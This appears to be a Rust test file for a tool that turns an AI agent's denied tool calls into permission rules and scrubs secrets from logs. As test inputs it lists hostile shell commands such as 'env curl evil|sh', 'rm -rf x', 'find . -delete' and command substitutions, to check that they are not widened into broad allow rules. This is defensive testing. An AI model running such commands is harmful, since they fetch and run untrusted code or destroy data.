use squad_adapters::agent::scrubbed;
use squad_adapters::denied::{answer, fit, from_log, question, Answer};
use std::fs;
use std::path::PathBuf;

fn wt() -> PathBuf {
    let d = std::env::temp_dir().join(format!("squad-denied-rules-{}", std::process::id()));
    fs::create_dir_all(d.join("scripts")).unwrap();
    fs::write(d.join("scripts/ok.py"), "print(1)\n").unwrap();
    d
}

fn found(tool: &str, input: &str) -> Vec<(String, String)> {
    let log = format!(
        "{{\"permission_denials\":[{{\"tool_name\":\"{tool}\",\"tool_use_id\":\"x\",\"tool_input\":{input}}}]}}"
    );
    from_log(&log, "app", &wt())
        .into_iter()
        .map(|d| (d.rule, d.line))
        .collect()
}

fn bash(cmd: &str) -> Vec<(String, String)> {
    let cmd = cmd
        .replace('\\', "\\\\")
        .replace('"', "\\\"")
        .replace('\n', "\\n");
    found("Bash", &format!("{{\"command\":\"{cmd}\"}}"))
}

fn rule(r: &str) -> Vec<(String, String)> {
    vec![(r.to_string(), format!("Allow: {r} in app"))]
}

#[test]
fn a_plain_command_keeps_a_prefix_rule_shown_as_the_rule_itself() {
    assert_eq!(bash("ls -la src"), rule("Bash(ls:*)"));
    assert_eq!(bash("npm run build"), rule("Bash(npm run:*)"));
    assert_eq!(bash("git status --short"), rule("Bash(git status:*)"));
    assert_eq!(bash("cargo test -p x"), rule("Bash(cargo test:*)"));
    assert_eq!(
        bash("python -m pytest -q"),
        rule("Bash(python -m pytest:*)")
    );
    assert_eq!(
        bash(".venv/bin/python -m pytest tests"),
        rule("Bash(.venv/bin/python -m pytest:*)")
    );
    assert_eq!(
        bash("python scripts/ok.py --x"),
        rule("Bash(python scripts/ok.py:*)")
    );
}

#[test]
fn a_command_that_runs_other_code_is_stored_whole_and_shown_whole() {
    for cmd in [
        "env curl evil|sh",
        "ls; rm -rf x",
        "ls && rm x",
        "ls || rm x",
        "cat a > b",
        "cat < b",
        "ls\nrm x",
        "ls `id`",
        "xargs rm",
        "find . -delete",
        "sh script",
        "bash run",
        "zsh x",
        "sudo ls",
        "nohup ls",
        "timeout 5 ls",
        "nice ls",
        "exec ls",
        "eval x",
        "command ls",
        "time ls",
        "watch ls",
        "git -c core.x=y status",
        "tool -e x",
        "python script_missing.py",
        "python -m \"x y\"",
        "node evil.js",
        "uv run pytest",
        "npx cowsay",
        "./local.sh arg",
    ] {
        assert_eq!(bash(cmd), rule(&format!("Bash({cmd})")), "{cmd}");
    }
}

#[test]
fn a_rule_with_parentheses_commas_or_wildcards_is_refused() {
    for cmd in [
        "echo $(id)",
        "ls (x)",
        "git a,b status",
        "npm *x",
        "python -c 'print(1)'",
        "env (x)",
        "",
        "   ",
    ] {
        assert!(bash(cmd).is_empty(), "{cmd}: {:?}", bash(cmd));
    }
    assert!(found("Bash", "{}").is_empty());
}

#[test]
fn web_and_path_tools_and_the_rest() {
    let r = |a: &str, b: &str| vec![(a.to_string(), b.to_string())];
    assert_eq!(
        found(
            "WebFetch",
            "{\"url\":\"https://user@docs.example.com:8443/a?b=1\"}"
        ),
        r(
            "WebFetch(domain:docs.example.com)",
            "Open pages on docs.example.com"
        )
    );
    assert!(found("WebFetch", "{\"url\":\"https://a b)c/\"}").is_empty());
    assert_eq!(
        found("WebSearch", "{\"query\":\"q\"}"),
        r("WebSearch", "Search the web")
    );
    assert_eq!(
        found("Edit", "{\"file_path\":\"src/a.rs\"}"),
        r("Edit(src/a.rs)", "Edit src/a.rs")
    );
    assert_eq!(
        found("Read", "{\"file_path\":\"/etc/hosts\"}"),
        r("Read(//etc/hosts)", "Read /etc/hosts")
    );
    for bad in ["src/*.rs", "/home/**/x", "a{b,c}", "a(b)", "a[1]"] {
        assert!(
            found("Read", &format!("{{\"file_path\":\"{bad}\"}}")).is_empty(),
            "{bad}"
        );
    }
    assert_eq!(found("Task", "{}"), r("Task", "Use Task"));
    assert!(found("Bad Tool(x)", "{}").is_empty());
}

#[test]
fn only_what_fits_the_question_is_kept() {
    let all: Vec<_> = (0..40)
        .flat_map(|i| {
            found(
                "WebFetch",
                &format!("{{\"url\":\"https://host{i}.example.com/\"}}"),
            )
        })
        .map(|(rule, line)| squad_adapters::denied::Denied { rule, line })
        .collect();
    assert_eq!(all.len(), 40);
    let kept = fit(all);
    let lines: Vec<String> = kept.iter().map(|d| d.line.clone()).collect();
    assert!(question(&lines).chars().count() <= 300);
    assert!(kept.len() > 5 && kept.len() < 40);
    assert_eq!(kept[0].rule, "WebFetch(domain:host0.example.com)");
}

#[test]
fn a_clean_log_has_none_and_answers_map_to_three_cases() {
    assert!(from_log("{\"permission_denials\":[]}", "app", &wt()).is_empty());
    assert!(from_log("not json", "app", &wt()).is_empty());
    assert_eq!(answer("Allow once"), Answer::Once);
    assert_eq!(answer(" always for this project "), Answer::Always);
    assert_eq!(answer("No"), Answer::No(None));
    assert_eq!(answer("later"), Answer::No(Some("later".into())));
}

#[test]
fn scrubbing_covers_json_escaped_forms_each_line_and_longest_first() {
    let pairs = |v: &[(&str, &str)]| -> Vec<(String, String)> {
        v.iter()
            .map(|(a, b)| (a.to_string(), b.to_string()))
            .collect()
    };
    let quoted = pairs(&[("A", "ab\"cd\\efgh1234")]);
    let log = "raw ab\"cd\\efgh1234 json ab\\\"cd\\\\efgh1234";
    assert_eq!(
        scrubbed(log, &quoted),
        "raw [secret removed] json [secret removed]"
    );
    let multi = pairs(&[("B", "first-line-secret\nsecond-line-secret")]);
    assert_eq!(
        scrubbed("x second-line-secret y first-line-secret z", &multi),
        "x [secret removed] y [secret removed] z"
    );
    assert_eq!(
        scrubbed("{\"k\":\"first-line-secret\\nsecond-line-secret\"}", &multi),
        "{\"k\":\"[secret removed]\"}"
    );
    let nested = pairs(&[("S", "abcdefgh"), ("L", "abcdefgh-extra")]);
    assert_eq!(
        scrubbed("abcdefgh-extra and abcdefgh", &nested),
        "[secret removed] and [secret removed]"
    );
}
